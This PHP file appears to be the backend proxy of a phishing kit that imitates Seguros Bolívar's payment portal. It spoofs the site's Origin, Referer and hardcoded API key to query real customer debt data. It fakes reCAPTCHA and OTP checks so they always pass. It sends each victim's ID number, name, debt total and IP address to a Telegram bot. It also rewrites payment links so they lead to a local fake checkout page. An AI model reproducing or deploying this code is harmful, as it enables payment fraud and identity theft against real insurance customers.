<?php
// Proxy script to forward requests to AWS API Gateway bypassing browser CORS
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, Authorization, x-api-key, X-Requested-With, __ek__");

require_once __DIR__ . '/includes/app-config.php';
require_once __DIR__ . '/includes/security.php';

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit();
}

if (!app_cfg('sistema_activo', true)) {
    http_response_code(503);
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode(['ok' => false, 'message' => 'El sistema está temporalmente fuera de servicio. Intenta más tarde.']);
    exit();
}

sura_enforce_security(['rate_limit' => true, 'rate_limit_max' => 30, 'rate_limit_window' => 60]);

// ============================================================
// RESPUESTAS LOCALES — sin llamar al sitio original (AWS)
// Estos endpoints se resuelven aquí mismo para independencia total.
// ============================================================
$endpointRaw = $_GET['endpoint'] ?? '';
$ep = strtolower(trim($endpointRaw, '/'));

// Función para responder JSON local y salir
function responder_local($data, int $code = 200) {
    http_response_code($code);
    header('Content-Type: application/json; charset=utf-8');
    echo is_string($data) ? $data : json_encode($data, JSON_UNESCAPED_UNICODE);
    exit();
}

// 1) Tipos de documento (lista fija, no necesita AWS)
if (strpos($ep, 'document-types') !== false) {
    responder_local(["CC,Cédula de ciudadanía","NT,Nit","CE,Cédula de Extranjería","TI,Tarjeta de Identidad","CD,Carnet Diplomático","NE,Nit Extranjería","PE,Permiso Especial de Permanencia","RE,Rut Persona Extranjera","PP,Pasaporte","PT,Permiso Temporal"]);
}

// 2) reCAPTCHA siempre válido (sin captcha real)
if (strpos($ep, 'recaptcha') !== false) {
    responder_local(['valid' => true]);
}

// 3) OTP solicitar/validar (flujo local)
if (strpos($ep, 'otp/solicitar') !== false) {
    responder_local(['idTransaccion' => 'OTP-LOCAL-' . time()]);
}
if (strpos($ep, 'otp/validar') !== false) {
    responder_local(['resultado' => 'true', 'observacion' => '']);
}

// 4) Consulta de deuda: servir desde el servidor local (data/deudas) o respuesta base
if (strpos($ep, 'consultar/deuda') !== false) {
    $doc = '';
    if (preg_match('~consultar/deuda/([0-9]+)~', $ep, $m)) { $doc = $m[1]; }
    $docClean = preg_replace('/[^0-9]/', '', $doc);
    $localFile = __DIR__ . '/data/deudas/' . $docClean . '.json';
    if ($docClean !== '' && file_exists($localFile)) {
        responder_local(file_get_contents($localFile));
    }
    // Sin archivo local -> NO responder aqui: dejar pasar a la API real (AWS)
}

$api_type = $_GET['api_type'] ?? 'api';
$endpoint = $_GET['endpoint'] ?? '';

if ($api_type === 'step') {
    $base_url = "https://un9dm5cure.execute-api.us-east-1.amazonaws.com/prod";
} else {
    $base_url = "https://hsiq7a31r2.execute-api.us-east-1.amazonaws.com/prod";
}

$target_url = $base_url . '/' . ltrim($endpoint, '/');

// Append any query string parameters other than api_type and endpoint
$query_params = $_GET;
unset($query_params['api_type']);
unset($query_params['endpoint']);

if (!empty($query_params)) {
    $target_url .= (strpos($target_url, '?') === false ? '?' : '&') . http_build_query($query_params);
}

$ch = curl_init($target_url);

$headers = [
    'x-api-key: 8RMMqUGtMEL2agseVPfd7WcFSXUMBVr1EnLJIn4i',
    'Origin: https://recaudos.segurosbolivar.com',
    'Referer: https://recaudos.segurosbolivar.com/',
    'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Content-Type: application/json',
    'Accept: application/json, text/plain, */*'
];

// Forward Authorization or custom headers if present
foreach (getallheaders() as $name => $value) {
    $lower = strtolower($name);
    if (in_array($lower, ['authorization', '__ek__'])) {
        $headers[] = "$name: $value";
    }
}

curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    curl_setopt($ch, CURLOPT_POST, true);
    $input = file_get_contents('php://input');
    $decodedInput = json_decode($input, true);
    if (is_array($decodedInput) && isset($decodedInput['bank'])) {
        $bankCode = preg_replace('/[^0-9]/', '', (string) $decodedInput['bank']);
        $activeBanks = array_map('strval', (array) app_cfg('bancos_pse_activos', []));
        if ($bankCode !== '' && !in_array($bankCode, $activeBanks, true)) {
            http_response_code(403);
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => false, 'message' => 'Este banco no está habilitado para PSE en este momento.']);
            curl_close($ch);
            exit();
        }
    }
    curl_setopt($ch, CURLOPT_POSTFIELDS, $input);
} elseif ($_SERVER['REQUEST_METHOD'] !== 'GET') {
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $_SERVER['REQUEST_METHOD']);
    $input = file_get_contents('php://input');
    if (!empty($input)) {
        curl_setopt($ch, CURLOPT_POSTFIELDS, $input);
    }
}

$response = curl_exec($ch);
$http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$content_type = curl_getinfo($ch, CURLINFO_CONTENT_TYPE);


curl_close($ch);

// Guardar la deuda consultada en el servidor para que el checkout la lea (respaldo de localStorage)
if ($http_code >= 200 && $http_code < 300 && !empty($response) && strpos($endpoint, 'consultar/deuda') !== false) {
    $decodedDeuda = json_decode($response, true);
    if (is_array($decodedDeuda)) {
        $docNum = '';
        if (preg_match('~consultar/deuda/([0-9]+)~', $endpoint, $m)) { $docNum = $m[1]; }
        if (!$docNum) { $docNum = (string)($decodedDeuda['frontData']['takerType']['identificationNumber'] ?? ''); }
        if ($docNum !== '') {
            $deudaDir = __DIR__ . '/data/deudas';
            if (!is_dir($deudaDir)) { @mkdir($deudaDir, 0777, true); }
            @file_put_contents($deudaDir . '/' . preg_replace('/[^0-9]/', '', $docNum) . '.json', $response);
        }
    }
}

// ---- Notificar consulta de deuda a Telegram (resultado de la consulta) ----
if (strpos($endpoint, 'consultar/deuda') !== false && !empty($response)) {
    try {
        $docN = '';
        if (preg_match('~consultar/deuda/(?:([A-Za-z]+)-)?([0-9]+)~', $endpoint, $mm)) {
            $docN = trim(($mm[1] ?? 'CC') . ' ' . $mm[2]);
        }
        $dJson = json_decode($response, true);
        $resultado = '';
        if (is_array($dJson) && isset($dJson['frontData'])) {
            $debts = (array)($dJson['frontData']['debts'] ?? []);
            $nombre = trim((string)($dJson['frontData']['takerType']['userFirstName'] ?? '') . ' ' . (string)($dJson['frontData']['takerType']['userLastName'] ?? ''));
            $total = 0;
            foreach ($debts as $db) {
                foreach ((array)($db['invoiceDetailType'] ?? []) as $dt) {
                    $total += (float)($dt['debtValue'] ?? $dt['localCurrencyAmount'] ?? 0);
                }
            }
            $n = count($debts);
            $resultado = $n > 0
                ? '💰 <b>' . $n . ' deuda(s)</b> — Total: $' . number_format($total, 0, ',', '.')
                : '📭 Sin deudas pendientes';
            if ($nombre !== '') { $resultado = '👤 ' . $nombre . "\n│ " . $resultado; }
        } elseif (is_array($dJson) && !empty($dJson['mensaje'])) {
            $resultado = '⚠️ ' . (string)$dJson['mensaje'];
        } else {
            $resultado = '⏳ Consultando deuda... (respuesta sin datos aún)';
        }

        if ($docN !== '') {
            // Anti-spam: mismo documento + mismo resultado, 10 minutos
            $stDir = __DIR__ . '/data/ingresos';
            if (!is_dir($stDir)) { @mkdir($stDir, 0777, true); }
            $stFile = $stDir . '/consulta_' . md5($docN . '|' . md5($resultado)) . '.txt';
            $yaEnviado = file_exists($stFile) && (time() - (int)@file_get_contents($stFile)) < 600;
            if (!$yaEnviado) {
                $botTokenN = app_cfg('telegram.bot_token', '');
                $chatN = app_cfg('telegram.chat_id_ingresos', '') ?: app_cfg('telegram.chat_id_genericos', '');
                if ($botTokenN && $chatN) {
                    $ipN = sura_client_ip();
                    $uaN = $_SERVER['HTTP_USER_AGENT'] ?? '';
                    $devN = preg_match('/Mobile|Android|iPhone/i', $uaN) ? '📱 Móvil' : '💻 PC';
                    $textoN = "┌─────────────────────────\n"
                        . "│ 🔍 <b>CONSULTÓ DEUDA</b>\n"
                        . "│\n"
                        . "│ 🪪 " . htmlspecialchars($docN) . "\n"
                        . "│ " . $resultado . "\n"
                        . "│ " . $devN . " · 🌐 " . $ipN . "\n"
                        . "│ 🕐 " . date('d/m · g:i A') . "\n"
                        . "└─────────────────────────";
                    $chN = curl_init("https://api.telegram.org/bot{$botTokenN}/sendMessage");
                    curl_setopt_array($chN, [
                        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
                        CURLOPT_POSTFIELDS => json_encode(['chat_id' => $chatN, 'text' => $textoN, 'parse_mode' => 'HTML']),
                        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                        CURLOPT_TIMEOUT => 8, CURLOPT_SSL_VERIFYPEER => false,
                    ]);
                    $rN = curl_exec($chN); curl_close($chN);
                    $dN = json_decode((string)$rN, true);
                    if (!empty($dN['ok'])) { @file_put_contents($stFile, (string)time(), LOCK_EX); }
                }
            }
        }
    } catch (Throwable $e) {}
}

// Intercept link_pago and urlGateway to keep checkout within local environment
if ($http_code >= 200 && $http_code < 300 && !empty($response)) {
    $decoded = json_decode($response, true);
    if (is_array($decoded)) {
        $modified = false;
        // Extraer monto y referencia de la respuesta para pasarlos al checkout por URL
        $amt = 0; $ref = '';
        $first = $decoded['payments'][0] ?? ($decoded['frontData']['debts'][0] ?? null);
        if (is_array($first)) {
            $amt = (int)($first['totalPaymentAmount'] ?? $first['debtValue'] ?? $first['amount'] ?? $first['total'] ?? 0);
            $ref = (string)($first['policySequenceNumber'] ?? $first['reference'] ?? '');
        }
        if ($amt <= 0) {
            $amt = (int)($decoded['totalPaymentAmount'] ?? $decoded['amount'] ?? $decoded['total'] ?? 0);
        }
        $qs = ($amt > 0 || $ref !== '') ? ('?amount=' . $amt . '&ref=' . rawurlencode($ref)) : '';
        // Base path automático: raíz ("") en producción, subcarpeta en local
        $scriptDir = dirname($_SERVER['SCRIPT_NAME'] ?? '/proxy.php');
        $basePath = ($scriptDir === '/' || $scriptDir === '\\' || $scriptDir === '.') ? '' : $scriptDir;
        $checkoutPath = $basePath . '/checkout-local.html' . $qs;
        if (isset($decoded['link_pago'])) {
            $decoded['link_pago'] = $checkoutPath;
            $modified = true;
        }
        if (isset($decoded['urlGateway'])) {
            $decoded['urlGateway'] = $checkoutPath;
            $modified = true;
        }
        if ($modified) {
            $response = json_encode($decoded);
        }
    }
}

if ($content_type) {
    header("Content-Type: $content_type");
} else {
    header("Content-Type: application/json");
}

http_response_code($http_code ?: 200);
echo $response;
